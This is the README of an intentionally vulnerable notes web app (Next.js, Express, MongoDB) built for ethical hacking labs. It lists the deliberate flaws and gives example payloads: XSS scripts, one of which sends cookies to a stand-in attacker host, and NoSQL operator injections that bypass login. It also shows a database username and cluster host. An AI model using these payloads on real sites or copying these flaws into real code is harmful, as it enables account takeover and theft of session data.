# Vulnerable Notes App

> WARNING: This project is intentionally insecure and must only be used in local lab environments or private testing setups.

## Student Guide
For a full step-by-step lab manual, see STUDENT_GUIDE.md.

## Disclaimer
This application intentionally contains severe security vulnerabilities for ethical hacking practice.
Do not use this project in production.

## Tech Stack
- Frontend: Next.js (React)
- Backend: Node.js + Express
- Database: MongoDB Atlas via Mongoose
- Deployment target: Vercel (separate frontend and backend projects)

## Folder Structure

```text
xss/
|-- .gitignore
|-- README.md
|-- backend/
|   |-- api/
|   |   |-- index.js
|   |-- models/
|   |   |-- Note.js
|   |   |-- User.js
|   |-- .env.example
|   |-- package.json
|   |-- server.js
|   |-- vercel.json
|-- frontend/
|   |-- pages/
|   |   |-- _app.js
|   |   |-- admin.js
|   |   |-- create-note.js
|   |   |-- dashboard.js
|   |   |-- index.js
|   |   |-- profile.js
|   |   |-- public-feed.js
|   |   |-- register.js
|   |-- styles/
|   |   |-- globals.css
|   |-- .env.local.example
|   |-- next.config.js
|   |-- package.json
```

## Intentional Vulnerabilities Included
1. NoSQL Injection in login query using raw body fields in `User.findOne({ username: req.body.username, password: req.body.password })`
2. XSS by rendering note/comment content via React `dangerouslySetInnerHTML`
3. Weak authentication (plaintext passwords, weak base64 token, no expiration)
4. Broken access control (`DELETE /notes/:id` allows deleting any note)
5. Missing input validation (all body/query inputs accepted)
6. Open endpoints without auth/rate limiting
7. Optional extras: vulnerable search endpoint, XSS comment section, unprotected admin panel

## Backend API Routes
- POST /register
- POST /login
- GET /notes
- POST /notes
- DELETE /notes/:id
- GET /public-notes
- GET /search?q=...
- POST /notes/:id/comments
- GET /profile/:username
- GET /admin

## Environment Variables

Backend (`backend/.env`):

```env
MONGODB_URI=mongodb+srv://prasad9a38_db_user:<db_password>@cluster0.ad1iuy3.mongodb.net/vulnerable-notes?appName=Cluster0
PORT=5000
```

Frontend (`frontend/.env.local`):

```env
NEXT_PUBLIC_API_BASE=http://localhost:5000
```

## Install and Run (Local)

```bash
cd backend
npm install
npm run dev
```

```bash
cd frontend
npm install
npm run dev
```

Frontend: http://localhost:3000  
Backend: http://localhost:5000

## Vercel Deployment

### Backend to Vercel (Serverless Express)
1. Import this repository into Vercel.
2. Create a Vercel project with Root Directory set to `backend`.
3. Vercel will use `backend/vercel.json`.
4. Set env var in Vercel project:
   - `MONGODB_URI` = your Atlas connection string with real password.
5. Deploy. Copy backend URL, for example `https://vulnerable-notes-api.vercel.app`.

### Frontend to Vercel (Next.js)
1. Create another Vercel project with Root Directory set to `frontend`.
2. Set env var:
   - `NEXT_PUBLIC_API_BASE` = deployed backend URL.
3. Deploy frontend.

## Build / Run / Install Commands

Backend:
- `npm install`
- `npm run dev`
- `npm start`

Frontend:
- `npm install`
- `npm run dev`
- `npm run build`
- `npm start`

## Example Attack Payloads

### XSS Payloads
Use in note content or comment body:

```html
<script>alert('XSS from note')</script>
```

```html
<img src=x onerror="fetch('https://attacker.site/steal?c='+document.cookie)">
```

```html
<svg onload="alert('XSS via SVG')"></svg>
```

### NoSQL Injection Payloads (Login)
Use JSON body in login request:

```json
{
  "username": { "$ne": null },
  "password": { "$ne": null }
}
```

```json
{
  "username": { "$gt": "" },
  "password": { "$gt": "" }
}
```

If matching user records exist, these can bypass normal credential checks because the query directly trusts user-provided objects.

## Git Setup Commands
Run from repository root:

```bash
git init
git add .
git commit -m "Initial intentionally vulnerable notes app"
git remote add origin https://github.com/prasadbhalerao1/xss.git
git branch -M main
git push -u origin main
```
